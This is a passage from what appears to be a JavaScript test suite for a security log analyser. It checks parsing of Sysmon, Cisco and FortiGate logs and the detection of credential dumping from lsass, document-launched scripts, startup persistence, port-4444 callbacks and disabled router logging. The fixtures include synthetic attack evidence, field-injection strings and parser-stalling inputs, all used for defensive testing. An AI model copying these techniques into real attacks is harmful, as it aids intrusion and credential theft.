  assert.equal(gate.invalidate(), true);
  assert.equal(gate.current(old), false);
  const now = gate.begin();
  assert.notEqual(now, old);
  assert.equal(gate.finish(old), false, 'late completion cannot enable the new request button');
  assert.equal(gate.pending(), true); assert.equal(gate.current(now), true);
  assert.equal(gate.finish(now), true);
  assert.equal(gate.pending(), false); assert.equal(gate.current(now), false);
  assert.equal(gate.invalidate(), false);
  assert.equal(gate.finish(null), false);
});

test('response-plan checkmarks follow identical actions, not their former positions', () => {
  const text = SCENARIOS.find(x => x.id === 'ransomware').text;
  const p = parseLogs(text);
  const originalFindings = runRules(p.events, DEFAULTS);
  const original = buildStorylines(originalFindings, p.events, DEFAULTS);
  const s = original[0], old = responsePlan(s);
  const get = (steps, pattern) => steps.findIndex(p => pattern.test(p.text));
  const block = get(old, /^Block /), disconnect = get(old, /^Disconnect /), reset = get(old, /^Reset the password/), remove = get(old, /^Delete the scheduled task/);
  const checked = Object.fromEntries([block,disconnect,reset,remove].map(i => [`${s.src}:${i}`, true]));
  const proofs = planCompletionProofs(original, checked);
  assert.deepEqual(recheckPlanCompletions(original, checked, proofs), { plan: checked, cleared: 0 });
  const changedFindings = runRules(p.events, DEFAULTS, { 'recovery-off': false });
  const changed = buildStorylines(changedFindings, p.events, DEFAULTS), next = responsePlan(changed[0]);
  assert.notEqual(get(next, /^Block /), block);
  const result = recheckPlanCompletions(changed, checked, JSON.parse(JSON.stringify(proofs)));
  assert.deepEqual(result, { plan: { [`${s.src}:${get(next, /^Block /)}`]: true, [`${s.src}:${get(next, /^Delete the scheduled task/)}`]: true }, cleared: 2 });
  assert.ok(!result.plan[`${s.src}:${get(next, /^Reset the password/)}`], 'changed evidence context requires review');
  assert.deepEqual(recheckPlanCompletions(changed, checked), { plan: {}, cleared: 4 });
  assert.deepEqual(recheckPlanCompletions(original, {}, proofs), { plan: {}, cleared: 0 }, 'proof alone is not a checkmark');
});

test('clearing event filters restores all rows without changing chosen line order or case data', () => {
  const events = [{n: 1, raw: 'alpha'}, {n: 2, raw: 'beta'}, {n: 3, raw: 'gamma'}];
  const finding = {id: 'a', evidence: [events[1]]};
  const state = {events, query: 'beta', timeRange: {group:'untimed'}, evidenceFinding: finding.id, eventPage: 2, lastFirst: true, verdicts: {a: 'confirmed'}};
  assert.equal(eventFiltersActive(state.query, state.timeRange, state.evidenceFinding), true);
  assert.equal(eventFiltersActive(' ', state.timeRange, null), true);
  assert.equal(eventFiltersActive('', null, Symbol('all')), true);
  assert.equal(eventFiltersActive('alpha', null, null), true);
  assert.deepEqual(selectEvents(events, state.query, state.timeRange, finding).rows.map(e => e.n), [2]);
  Object.assign(state, emptyEventFilters());
  assert.equal(eventFiltersActive(state.query, state.timeRange, state.evidenceFinding), false);
  assert.equal(state.eventPage, 0);
  const rows = selectEvents(state.events, state.query, state.timeRange, state.evidenceFinding).rows;
  assert.deepEqual(orderEventRows(rows, state.lastFirst).map(e => e.n), [3, 2, 1]);
  assert.equal(state.events, events);
  assert.deepEqual(state.verdicts, {a: 'confirmed'});
});

test('hunt lead filter preserves access to empty and unavailable hunts', () => {
  const rows = [{ r: { rows: [{ label: 'lead' }] } }, { r: { rows: [], note: 'Needs cloud records.' } }, { r: { rows: [] } }];
  assert.deepEqual(huntLeadMode(rows), { count: 1, canFilter: true, onlyLeads: false });
  assert.deepEqual(huntLeadMode(rows, true), { count: 1, canFilter: true, onlyLeads: true });
  assert.deepEqual(huntLeadMode(rows.slice(1), true), { count: 0, canFilter: false, onlyLeads: false });
  assert.deepEqual(huntLeadMode(rows.slice(0, 1), true), { count: 1, canFilter: false, onlyLeads: false });
  assert.equal(rows[1].r.note, 'Needs cloud records.');
});

test('stop it next time: safeguards fit the attack, name real findings and stay short', () => {
  const says = (id, verdicts) => analyze(SCENARIOS.find(s => s.id === id).text).storylines.flatMap(s => prevention(s, verdicts));
  const text = id => says(id).map(p => p.text).join('\n');
  assert.match(text('breach'), /Turn off SSH password logins on web-01/);
  assert.match(text('ransomware'), /one backup that this network can't reach/);
  assert.match(text('ransomware'), /second step/, 'Windows logins are not told to use SSH keys');
  assert.match(text('webshell'), /files that people upload[\s\S]*admin rights away from www-data/);
  assert.match(text('prompts'), /passkeys/);
  for (const s of SCENARIOS) for (const story of analyze(s.text).storylines) {
    const items = prevention(story);
    assert.ok(items.length <= 3 && new Set(items.map(p => p.text)).size === items.length, s.id);
    for (const p of items) assert.ok(story.findings.includes(p.finding) && p.text.length < 110, `${s.id}: ${p.text}`);
    const times = items.map(p => stepTime(p.finding)).filter(Number.isFinite);
    assert.deepEqual(times, times.slice().sort((a, b) => a - b), `${s.id}: oldest step first`);
  }
});

test('extra prevention guidance keeps the priority three, exact evidence and harmless exclusions', () => {
  for (const sample of SCENARIOS) for (const story of analyze(sample.text).storylines) {
    const { top, more } = preventionGroups(story);
    assert.deepEqual(top, prevention(story));
    const all = [...top, ...more];
    assert.ok(all.every(p => story.findings.includes(p.finding)));
    assert.equal(new Set(all.map(p => p.text)).size, all.length, sample.id);
    for (const group of [top, more]) {
      const times = group.map(p => stepTime(p.finding)).filter(Number.isFinite);
      assert.deepEqual(times, times.slice().sort((a,b) => a-b), sample.id);
    }
    const benign = Object.fromEntries(story.findings.map(f => [f.id,'benign']));
    assert.deepEqual(preventionGroups(story, benign), {top:[], more:[]});
  }
  const story = analyze(SCENARIOS.find(s => s.id === 'ransomware').text).storylines[0];
  const { top, more } = preventionGroups(story);
  assert.equal(top.length, 3);
  assert.deepEqual(more.map(p => p.finding.id), ['defender-off:frontdesk']);
  assert.equal(more[0].text, 'Turn on tamper protection in Microsoft Defender.');
  assert.deepEqual(more[0].commands, []);
  assert.deepEqual(preventionGroups(story, {'defender-off:frontdesk':'benign'}), {top, more:[]});
});

test('stop it next time: applicable safeguards offer read-only checks, and the rest show none', () => {
  const all = SCENARIOS.flatMap(s => analyze(s.text).storylines.flatMap(story => prevention(story).map(p => ({ id: s.id, ...p }))));
  const about = pattern => all.filter(p => pattern.test(p.text));
  const only = (p, start) => { assert.equal(p.commands.length, 1, `${p.id}: ${p.text}`); assert.ok(p.commands[0].text.startsWith(start), p.commands[0].text); };
  const ssh = about(/^Turn off SSH password logins/); assert.ok(ssh.length);
  for (const p of ssh) {
    only(p, "sudo sshd -T | grep");
    assert.match(p.commands[0].system, /test key access/, 'nobody is locked out by surprise');
  }
  // Nothing from the log goes into these commands.
  const known = new Map(); for (const p of all) for (const c of p.commands) { const text = known.get(c.system) ?? c.text; assert.equal(c.text, text, p.id); known.set(c.system, text); }
  for (const p of all) if (!/SSH|direct logins as root|LSA protection|email forwarding|S3 Block Public Access/.test(p.text)) assert.deepEqual(p.commands, [], p.text);
  // Each command only fits the system that wrote the evidence.
  const linux = [{ parser: 'sshd', category: 'auth', fields: {} }], windows = [{ parser: 'windows', fields: {} }], m365 = [{ parser: 'json', fields: { service: 'microsoft365' } }], aws = [{ parser: 'json', type: 'Cloud files made public', fields: { arn: 'x', service: 's3', action: 'PutBucketPolicy' } }];
  const fits = { keysonly: linux, noroot: linux, lsa: windows, noforward: m365, nopublic: aws };
  for (const [action, own] of Object.entries(fits)) for (const events of [linux, windows, m365, aws]) assert.equal(commandsFor(action, null, events).length, events === own ? 1 : 0, action);
  assert.match(commandsFor('noroot', null, linux)[0].text, /permitrootlogin/i);
  assert.ok(commandsFor('lsa', null, windows)[0].text.includes('reg query "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa" /v RunAsPPL'));
});

test('stop it next time: harmless findings and blocked probing add nothing, and the report lists the rest', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'breach').text), story = r.storylines[0];
  const harmless = Object.fromEntries(story.findings.map(f => [f.id, 'benign']));
  assert.deepEqual(prevention(story, harmless), []);
  assert.deepEqual(prevention({ findings: story.findings.filter(f => ['port-sweep', 'web-scan'].includes(f.rule.id)) }), []);
  const report = verdicts => toMarkdown({ name: 'Case', ...r, verdicts, notes: {}, caseNotes: '', cfg: DEFAULTS });
  assert.match(report({}), /#### Stop it next time\n\n- Keep the website's software/);
  assert.doesNotMatch(report(harmless), /Stop it next time/);
});


test('one finding offers only its own safeguard, even outside a storyline', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'breach').text);
  const f = r.findings.find(f => f.rule.id === 'success-after-fail');
  assert.ok(f);
  assert.match(findingSafeguard(f), /Turn off SSH password logins/);
  assert.equal(findingSafeguard(f, 'confirmed'), findingSafeguard(f));
  assert.equal(findingSafeguard(f, 'benign'), null);
  assert.equal(findingSafeguard({ ...f, rule: { ...f.rule, id: 'custom-unmapped' } }), null);
  const web = r.findings.find(f => f.rule.id === 'web-exploit');
  assert.match(findingSafeguard(web), /website/);
  assert.notEqual(findingSafeguard(web), findingSafeguard(f));
});

// Sysmon events as Event Viewer saves them.
const sysEvent = (id, min, data) => winEvent(id, 0, data).replace('<Channel>Security<', '<Channel>Microsoft-Windows-Sysmon/Operational<').replace('T15:00:00', `T15:${String(min).padStart(2, '0')}:00`);
const sysmon = (...xml) => analyze(prepare(xml.join('')).text), SYS32 = 'C:\\Windows\\System32\\', OFFICE = 'C:\\Program Files\\Microsoft Office\\root\\Office16\\';
const started = (parent, image, min = 0, more = {}) => sysEvent(1, min, { User: 'CORP\\pat', Image: image, CommandLine: `"${image}"`, ParentImage: parent, ...more });
const dials = (image, ip, min = 1, more = {}) => sysEvent(3, min, { User: 'CORP\\pat', Image: image, Initiated: 'true', Protocol: 'tcp', SourceIp: '10.0.0.5', DestinationIp: ip, DestinationPort: 443, ...more });

test('Sysmon XML: every event is read, and Windows\' own accounts are not people', () => {
  const r = sysmon(started('C:\\Windows\\explorer.exe', OFFICE + 'EXCEL.EXE'), dials('C:\\a.exe', '203.0.113.9'), dials('C:\\a.exe', '10.0.0.5', 2, { Initiated: 'false', SourceIp: '192.0.2.4' }),
    sysEvent(22, 3, { User: 'CORP\\pat', Image: 'C:\\a.exe', QueryName: 'x.example' }), sysEvent(5, 4, { Image: 'C:\\a.exe' }), started('C:\\b.exe', SYS32 + 'cmd.exe', 5, { User: 'NT AUTHORITY\\SYSTEM' }));
  assert.deepEqual(r.unparsed, []); assert.deepEqual(r.events.map(e => e.type), ['Process created', 'Program connected out', 'Program was connected to', 'Name looked up', 'Other Windows event', 'Process created']);
  assert.deepEqual([r.events[0].user, r.events[0].host, r.events[0].parser, r.events[1].fields.dst, r.events[1].fields.dport], ['pat', 'FRONT-DESK', 'sysmon', '203.0.113.9', 443]);
  assert.equal(r.events[5].user, undefined); assert.match(describeEvent(r.events[5]), /The SYSTEM account/);
  assert.deepEqual(r.findings, []);
  const forged = prepare(winEvent(4688, 1, { SubjectUserName: 'pat', CommandLine: 'x Channel=&quot;Microsoft-Windows-Sysmon/Operational&quot;' })).text;
  assert.equal(one(forged).parser, 'windows', 'a command cannot pretend to be Sysmon');
});

test('a document that starts a command fires; opening documents and running scripts by hand do not', () => {
  const hit = (...xml) => sysmon(...xml).findings.filter(f => f.rule.id === 'document-script');
  const [f] = hit(started(OFFICE + 'WINWORD.EXE', SYS32 + 'cmd.exe'), dials(SYS32 + 'cmd.exe', '203.0.113.9'), dials('C:\\Program Files\\b\\chrome.exe', '192.0.2.7'), dials(SYS32 + 'cmd.exe', '192.0.2.8', 45), dials(SYS32 + 'cmd.exe', '10.0.0.9'));
  assert.deepEqual(f.srcs, ['203.0.113.9'], 'only the script, only soon after, only outside'); assert.equal(f.confidence, 'high');
  assert.equal(hit(started(OFFICE + 'EXCEL.EXE', SYS32 + 'mshta.exe'))[0].confidence, 'medium');
  const plain = prepare(winEvent(4688, 1, { SubjectUserName: 'pat', NewProcessName: SYS32 + 'wscript.exe', ParentProcessName: OFFICE + 'OUTLOOK.EXE' })).text;
  assert.ok(ids(analyze(plain)).includes('document-script'), 'Windows\' own log names the parent too');
  assert.deepEqual(hit(started(OFFICE + 'OUTLOOK.EXE', OFFICE + 'WINWORD.EXE'), started('C:\\Windows\\explorer.exe', SYS32 + 'cmd.exe'), started(OFFICE + 'WINWORD.EXE', 'C:\\Windows\\splwow64.exe')), []);
});

test('Sysmon: password memory and startup entries fire for odd programs only', () => {
  const reads = (SourceImage, GrantedAccess = '0x1010', TargetImage = SYS32 + 'lsass.exe') => ids(sysmon(sysEvent(10, 0, { SourceImage, TargetImage, GrantedAccess, SourceUser: 'CORP\\pat' }))).includes('credential-dump');
  assert.ok(reads('C:\\Users\\Public\\a.exe')); assert.ok(reads(SYS32 + 'rundll32.exe', '0x1fffff')); assert.ok(reads('C:\\Users\\pat\\Windows\\System32\\svchost.exe'));
  for (const quiet of [[SYS32 + 'svchost.exe'], ['C:\\Program Files\\Shield\\av.exe'], ['C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4\\MsMpEng.exe'], ['C:\\a.exe', '0x1000'], ['C:\\a.exe', '0x1010', 'C:\\b.exe']]) assert.ok(!reads(...quiet), quiet.join());
  const starts = (id, data) => ids(sysmon(sysEvent(id, 0, { User: 'CORP\\pat', Image: 'C:\\a.exe', ...data }))).includes('startup-entry'), run = 'HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\';
  assert.ok(starts(13, { TargetObject: run + 'x', Details: 'C:\\Users\\Public\\a.exe' })); assert.ok(starts(11, { TargetFilename: 'C:\\Users\\pat\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.vbs' }));
  assert.ok(!starts(13, { TargetObject: run + 'OneDrive', Details: 'C:\\Users\\pat\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe' })); assert.ok(!starts(13, { TargetObject: 'HKLM\\Software\\x\\y', Details: 'C:\\Users\\Public\\a.exe' }));
  assert.ok(!starts(11, { TargetFilename: 'C:\\Users\\pat\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\desktop.ini' }));
});

test('the delivery note: one story about the address the file contacted, and nobody else is blamed', () => {
  const c = caseOf('attachment'), [s] = c.storylines, plan = responsePlan(s);
  assert.equal(c.storylines.length, 1); assert.equal(s.src, '203.0.113.77'); assert.match(shortAnswer(c).title, /break-in/);
  assert.deepEqual(c.findings.map(f => f.id).sort(), ['credential-dump', 'document-script', 'hidden-powershell', 'startup-entry'].map(r => `${r}:r.osei`));
  assert.match(plan.find(p => /reaching 203/.test(p.text)).commands[0].text, /-Direction Outbound -RemoteAddress 203\.0\.113\.77 /);
  assert.match(plan.map(p => p.text).join('\n'), /Disconnect DESK-11[\s\S]*PrintHelper/);
  assert.doesNotMatch(narrate(s).at(-1).text, /Command and Control/, 'it did contact someone');
  assert.ok(extractIndicators(c.findings, {}).addresses.includes('203.0.113.77'));
  const hidden = makeRedactor(c.events, c.lines); assert.ok(!/r\.osei|t\.vance|DESK-11|203\.0\.113/.test(c.lines.map(l => hidden(l.raw)).join('\n')));
});

test('every example can be solved from its log lines alone, without Signal\'s findings', () => {
  for (const s of SCENARIOS) {
    const { events } = parseLogs(s.text), seen = [s.text, ...events.map(describeEvent), ...events.map(e => decodePowerShell(e.fields?.command))].join('\n');
    // Counts and yes/no answers are worked out, not read off a line.
    for (const q of s.questions) if (!/^(yes|no|\d{1,2})$/i.test(q.a)) assert.ok([q.a, ...(q.also || [])].some(a => seen.toLowerCase().includes(a.toLowerCase())), `${s.id}: ${q.q}`);
  }
});

// Cisco IOS: a log server's time and name, a sequence number, the device's own time, then the message.
const ios = (sec, msg, host = 'rtr1') => `Dec 23 02:13:${String(sec).padStart(2, '0')} ${host} ${100 + sec}: Dec 23 2026 02:13:${String(sec).padStart(2, '0')}.250 UTC: %${msg}`;
const typed = (command, sec = 30, user = 'admin') => ios(sec, `PARSER-5-CFGLOG_LOGGEDCMD: User:${user}  logged command:${command}`);
const iosLogin = (ok, sec, user = 'admin', src = '203.0.113.9') => ios(sec, `SEC_LOGIN-${ok ? '5-LOGIN_SUCCESS: Login Success' : '4-LOGIN_FAILED: Login failed'} [user: ${user}] [Source: ${src}] [localport: 22]${ok ? '' : ' [Reason: Login Authentication Failed]'} at 02:13:04 UTC Wed Dec 23 2026`);
const guards = (...lines) => analyze(lines.join('\n')).findings.filter(f => f.rule.id === 'router-guard-off');

test('Cisco IOS: every way a line can start is read, and clocks stay honest', () => {
  const up = '%LINK-3-UPDOWN: Interface Gi0/1, changed state to up';
  const clock = line => { const e = one(line); return [e.parser, e.host, e.time?.clock, e.time && new Date(e.time.time).toISOString()]; };
  assert.deepEqual(clock(`Dec 23 02:13:05 rtr1 59: Dec 23 2026 02:13:04.250 UTC: ${up}`), ['cisco', 'rtr1', 'abs', '2026-12-23T02:13:04.250Z']);
  assert.deepEqual(clock(`002092: Mar  3 2026 11:41:48.681 EDT: ${up}`), ['cisco', undefined, 'local', '2026-03-03T11:41:48.681Z']);
  assert.equal(clock(`*Mar  9 2026 22:02:48.969 UTC: ${up}`)[2], 'local', 'the device was not sure of its clock');
  assert.deepEqual(clock(`Mar  9 21:04:27 192.168.15.201 59: *Mar  9 22:02:48.969: ${up}`).slice(0, 3), ['cisco', '192.168.15.201', 'local']);
  assert.equal(new Date(one(`Mar  9 21:04:27 192.168.15.201 59: *Mar  9 22:02:48.969: ${up}`).time.time).getUTCHours(), 21, 'the log server\'s time wins over an unsure device');
  assert.deepEqual(clock(`<189>2026-12-23T02:13:05Z rtr1 59: *Dec 23 02:13:04: ${up}`).slice(1, 3), ['rtr1', 'abs']);
  assert.equal(one(up).time, null);
});

test('Cisco IOS: logins, commands and access lists; a typed name cannot fake its address', () => {
  const bad = one(iosLogin(false, 4)), good = one(iosLogin(true, 5, 'n.silva', '0.0.0.0'));
  assert.deepEqual([bad.type, bad.user, bad.src], ['Failed login', 'admin', '203.0.113.9']); assert.deepEqual([good.type, good.src], ['Successful login', undefined]);
  assert.equal(one(iosLogin(false, 4, 'x] [Source: 10.0.0.1')).src, '203.0.113.9');
  assert.equal(one('Dec 23 02:13:04 web1 sshd[9]: Failed password for %SEC_LOGIN-5-LOGIN_SUCCESS: from 203.0.113.9 port 4 ssh2').parser, 'sshd');
  const acl = one(ios(6, 'SEC-6-IPACCESSLOGP: list 185 denied tcp 198.51.100.4(59078) (Gi0/0 0011.2233.4455) -> 192.0.2.1(417), 1 packet [0x279C8521]'));
  assert.deepEqual([acl.type, acl.src, acl.fields.dst, acl.fields.dport], ['Firewall deny', '198.51.100.4', '192.0.2.1', 417]);
  const change = one(ios(7, 'SYS-5-CONFIG_I: Configured from console by admin on vty0 (203.0.113.9)')); assert.deepEqual([change.type, change.user, change.src], ['Router settings changed', 'admin', '203.0.113.9']);
});

test('removing a router protection fires; ordinary settings do not', () => {
  for (const c of ['no logging host 10.0.4.30', 'no logging on', 'no logging buffered', 'no logging', 'no access-list 120', 'no ip access-list extended EDGE', 'no ip access-group EDGE in', 'no access-class 5 in', 'no login block-for', 'no aaa new-model']) assert.equal(guards(typed(c)).length, 1, c);
  for (const c of ['no logging console', 'no logging event link-status', 'logging host 10.0.4.30', 'access-list 120 permit tcp any any eq 443', 'no shutdown', 'ntp server 10.0.4.5', 'no ip http server', '!exec: enable']) assert.equal(guards(typed(c)).length, 0, c);
  const stop = ios(31, 'SYS-6-LOGGINGHOST_STARTSTOP: Logging to host 10.0.4.30 port 514 stopped - CLI initiated');
  assert.equal(guards(stop)[0].key, 'rtr1'); assert.deepEqual(guards(typed('no logging host 10.0.4.30'), stop).map(f => [f.key, f.evidence.length]), [['admin', 2]]);
  assert.equal(guards(stop.replace('stopped', 'started')).length, 0);
});

test('a guessed router password, a new admin and stopped logs are one break-in', () => {
  const c = caseOf('router'), s = c.storylines[0], plan = responsePlan(s);
  assert.deepEqual(c.unparsed, []); assert.equal(shortAnswer(c).title, 'This looks like a break-in');
  for (const id of ['success-after-fail', 'account-change', 'router-guard-off']) assert.ok(s.findings.some(f => f.rule.id === id), id);
  assert.deepEqual(plan.flatMap(p => p.commands).map(x => x.text), [
    'configure terminal\nip route 203.0.113.58 255.255.255.255 Null0\nend',
    'configure terminal\nno username support\nend',
    'show archive config differences system:running-config nvram:startup-config\nconfigure terminal\nlogging host 10.0.4.30\nend'
  ]);
  assert.match(prevention(s)[0].text, /router logins/);
  const hidden = makeRedactor(c.events, c.lines)(c.lines.map(l => l.raw).join('\n')); assert.doesNotMatch(hidden, /203\.0\.113\.58|User:admin|username support/);
});

// Cisco ASA: the firewall's own time has a year but usually no zone.
const asa = (sec, code, msg) => `Dec 23 2026 02:13:${String(sec).padStart(2, '0')} fw1 : %ASA-6-${code}: ${msg}`;
const ran = (command, sec = 30) => asa(sec, 111010, `User 'admin', running 'CLI' from IP 10.0.4.10, executed '${command}'`);

test('Cisco ASA: every way a line can start is read, and clocks stay honest', () => {
  const msg = '%ASA-6-305011: Built dynamic TCP translation';
  const clock = line => { const e = one(line); return [e.parser, e.host, e.time?.clock, e.time && new Date(e.time.time).toISOString()]; };
  assert.deepEqual(clock(`Dec 23 2026 02:13:04 fw1 : ${msg}`), ['asa', 'fw1', 'local', '2026-12-23T02:13:04.000Z']);
  assert.deepEqual(clock(`<166>Dec 23 2026 02:13:04: ${msg}`), ['asa', undefined, 'local', '2026-12-23T02:13:04.000Z']);
  assert.deepEqual(clock(`Dec 23 2026 02:13:04 UTC: ${msg}`), ['asa', undefined, 'abs', '2026-12-23T02:13:04.000Z']);
  assert.deepEqual(clock(`Dec 23 02:13:05 10.0.0.1 Dec 23 2026 02:13:04 fw1 : ${msg}`), ['asa', 'fw1', 'local', '2026-12-23T02:13:04.000Z']);
  assert.deepEqual(clock(`Dec 23 02:13:05 10.0.0.1 Dec 23 2026 02:13:04: ${msg}`).slice(0, 3), ['asa', '10.0.0.1', 'local']);
  assert.deepEqual(clock(`2026-12-23T02:13:05+00:00 local4.err fw1 ${msg}`), ['asa', 'fw1', 'abs', '2026-12-23T02:13:05.000Z']);
  assert.deepEqual(clock(`2026-12-23T02:13:05Z fw1 : ${msg}`).slice(0, 3), ['asa', 'fw1', 'abs']);
  assert.equal(one(msg).time, null);
  assert.equal(one('Dec 23 02:13:04 web1 sshd[9]: Failed password for %ASA-6-605005: from 203.0.113.9 port 4 ssh2').parser, 'sshd');
});

test('Cisco ASA: logins, and a typed name cannot fake its address', () => {
  const see = line => { const e = one(line); return [e.type, e.user, e.src]; };
  const wrong = (user, ip = '203.0.113.9') => `AAA user authentication Rejected : reason = Invalid password : local database : user = ${user} : user IP = ${ip}`;
  assert.deepEqual(see(asa(1, 113015, wrong('bob'))), ['Failed login', 'bob', '203.0.113.9']);
  assert.deepEqual(see(asa(1, 113015, wrong('*****'))), ['Failed login', undefined, '203.0.113.9']);
  assert.deepEqual(see(asa(1, 113015, wrong('x : user IP = 10.0.0.1'))).at(-1), '203.0.113.9');
  assert.deepEqual(see(asa(1, 113005, 'AAA user authentication Rejected : reason = AAA failure : server = 10.0.0.9 : user = bob')), ['Failed login', 'bob', undefined]);
  assert.deepEqual(see(asa(1, 605005, 'Login permitted from 10.0.4.10/5022 to inside:10.0.0.1/ssh for user "n.silva"')), ['Successful login', 'n.silva', '10.0.4.10']);
  assert.deepEqual(see(asa(1, 605004, 'Login denied from serial to console for user "admin"')), ['Failed login', 'admin', undefined]);
  assert.deepEqual(see(asa(1, 716001, 'Group <Staff> User <bob> IP <203.0.113.9> WebVPN session started.')), ['Successful login', 'bob', '203.0.113.9']);
  assert.deepEqual(see(asa(1, 113039, 'Group <Staff> User <x> IP <10.0.0.1> AnyConnect> IP <203.0.113.9> AnyConnect parent session started.')).at(-1), '203.0.113.9');
  const denied = 'Login denied from 203.0.113.9/5022 to outside:192.0.2.1/ssh for user "bob"';
  assert.deepEqual(parseLogs([asa(1, 113015, wrong('bob')), asa(1, 605004, denied), asa(9, 605004, denied)].join('\n')).events.map(e => e.type), ['Failed login', 'Failed login closed', 'Failed login'], 'one wrong password counts once');
});

test('Cisco ASA: connections name who started them', () => {
  const see = (code, msg) => { const e = one(asa(1, code, msg)); return [e.type, e.src, e.fields.dst, e.fields.dport]; };
  assert.deepEqual(see(302013, 'Built outbound TCP connection 7 for outside:203.0.113.9/4444 (203.0.113.9/4444) to inside:10.0.4.15/50212 (192.0.2.2/50212)'), ['Firewall allow', '10.0.4.15', '203.0.113.9', 4444]);
  assert.deepEqual(see(302013, 'Built inbound TCP connection 7 for outside:203.0.113.9/50212 (203.0.113.9/50212)(LOCAL\\bob) to inside:10.0.5.10/4444 (192.0.2.2/4444) (bob)'), ['Firewall allow', '203.0.113.9', '10.0.5.10', 4444]);
  assert.deepEqual(see(106023, 'Deny tcp src outside:203.0.113.9/40112 dst inside:192.0.2.2/23 by access-group "outside_in" [0x0, 0x0]'), ['Firewall deny', '203.0.113.9', '192.0.2.2', 23]);
  assert.deepEqual(see(106100, 'access-list outside_in denied tcp outside/203.0.113.9(40112) -> inside/10.0.5.10(23) hit-cnt 1 first hit [0x1, 0x2]'), ['Firewall deny', '203.0.113.9', '10.0.5.10', 23]);
  assert.deepEqual(see(106001, 'Inbound TCP connection denied from 203.0.113.9/40112 to 192.0.2.2/23 flags SYN on interface outside'), ['Firewall deny', '203.0.113.9', '192.0.2.2', 23]);
  const c2 = way => ids(analyze(asa(1, 302013, `Built ${way} TCP connection 7 for outside:203.0.113.9/4444 (203.0.113.9/4444) to inside:10.0.4.15/4444 (192.0.2.2/4444)`))).includes('c2-port');
  assert.equal(c2('outbound'), true); assert.equal(c2('inbound'), false);
});

test('Cisco ASA: made-up lines meant to stall the page stay quick', () => {
  const pad = ' '.repeat(40000), h = 'Dec 23 2026 02:13:04';
  for (const line of [`${h}${pad}x`, `${h} fw1${pad}x`, `Dec 23 02:13:04${pad}%ASA`, `${pad}%ASA-6-1`, `Dec 23 02:13:04 ${'a.'.repeat(20000)}`, asa(1, 113039, 'Group <' + '> User <'.repeat(5000)), asa(1, 113039, 'Group <' + '> User <a> IP <1.1.1.1> AnyConnect '.repeat(55)), asa(1, 302013, 'Built inbound TCP connection 1 for outside:' + '1.'.repeat(20000))]) {
    const t = performance.now(); parseLogs(line); const ms = performance.now() - t; assert.ok(ms < 250, `${Math.round(ms)} ms: ${line.slice(0, 60)}`);
  }
});

// FortiGate firewalls: key="value" pairs in any order.
const forti = (type, subtype, rest, sec = 4) => `date=2026-12-24 time=02:13:${String(sec).padStart(2, '0')} devname="FG1" devid="FGT60F0000000001" logid="0101039424" type="${type}" subtype="${subtype}" level="notice" vd="root" ${rest}`;

test('FortiGate: every way a line can start is read, and clocks stay honest', () => {
  const clock = line => { const e = one(line); return [e.parser, e.host, e.time.clock, new Date(e.time.time).toISOString()]; }, rest = 'action="logout" user="bob"';
  assert.deepEqual(clock(forti('event', 'system', rest)), ['fortigate', 'FG1', 'local', '2026-12-24T02:13:04.000Z']);
  assert.deepEqual(clock(`<189>${forti('event', 'system', `${rest} tz="-0500"`)}`), ['fortigate', 'FG1', 'abs', '2026-12-24T07:13:04.000Z']);
  assert.deepEqual(clock(`Dec 24 02:13:05 10.0.0.1 ${forti('event', 'system', `${rest} eventtime=1798099984214000000`)}`), ['fortigate', 'FG1', 'abs', '2026-12-24T08:13:04.214Z']);
  assert.equal(clock(forti('event', 'system', `${rest} eventtime=1798099984`))[3], '2026-12-24T08:13:04.000Z');
  assert.equal(one(forti('event', 'system', rest).replaceAll('"', '')).type, 'Session closed', 'values without quotes');
  assert.equal(one('date=2026-12-24 time=02:13:04 type="event" user="bob"')?.parser === 'fortigate', false, 'not without its log number');
});

test('FortiGate: logins, and a typed name cannot fake its address', () => {
  const see = line => { const e = one(line); return [e.type, e.user, e.src]; };
  const wrong = user => forti('event', 'vpn', `action="ssl-login-fail" remip=203.0.113.9 user="${user}" reason="sslvpn_login_permission_denied"`);
  assert.deepEqual(see(wrong('bob')), ['Failed login', 'bob', '203.0.113.9']);
  assert.deepEqual(see(wrong('N/A')), ['Failed login', undefined, '203.0.113.9']);
  assert.deepEqual(see(wrong('x" remip="10.0.0.1')), ['Failed login', 'x', undefined], 'two addresses, so neither is believed');
  assert.deepEqual(see(forti('event', 'system', 'user="admin" ui="ssh(203.0.113.9)" action="login" status="failed"')), ['Failed login', 'admin', '203.0.113.9']);
  assert.deepEqual(see(forti('event', 'system', 'user="admin" ui="jsconsole" action="login" status="success"')), ['Successful login', 'admin', undefined]);
  const up = (kind, more = '') => forti('event', 'vpn', `action="tunnel-up" tunneltype="${kind}" remip=203.0.113.9 ${more} user="bob"`);
  assert.deepEqual(parseLogs([up('ssl-web'), up('ssl-tunnel', 'tunnelip=10.9.0.4'), up('ssl-tunnel', 'tunnelip=10.9.0.5')].join('\n')).events.map(e => e.type), ['Successful login', 'VPN address given', 'Successful login'], 'one login counts once');
  assert.equal(one(forti('event', 'vpn', 'action="tunnel-up" tunneltype="ipsec" remip=203.0.113.9 user="N/A"')).type, 'Other FortiGate event', 'an office-to-office tunnel is nobody signing in');
});

test('FortiGate: connections, attacks and quiet logs', () => {
  const see = (src, dst, port, action) => { const e = one(forti('traffic', 'forward', `srcip=${src} srcport=5000 dstip=${dst} dstport=${port} proto=6 action="${action}"`)); return [e.type, e.fields.dport, Boolean(e.fields.inbound)]; };
  assert.deepEqual(see('203.0.113.9', '192.0.2.2', 23, 'deny'), ['Firewall deny', 23, false]);
  assert.deepEqual(see('203.0.113.9', '10.0.5.10', 443, 'client-rst'), ['Firewall allow', 443, true]);
  assert.deepEqual(see('10.0.4.15', '203.0.113.9', 443, 'close'), ['Firewall allow', 443, false]);
  assert.equal(see('10.0.4.15', '203.0.113.9', 443, 'ip-conn')[0], 'Other FortiGate event', 'a failed connection was not let through');
  const c2 = (src, dst) => ids(analyze(forti('traffic', 'forward', `srcip=${src} dstip=${dst} dstport=4444 action="accept"`))).includes('c2-port');
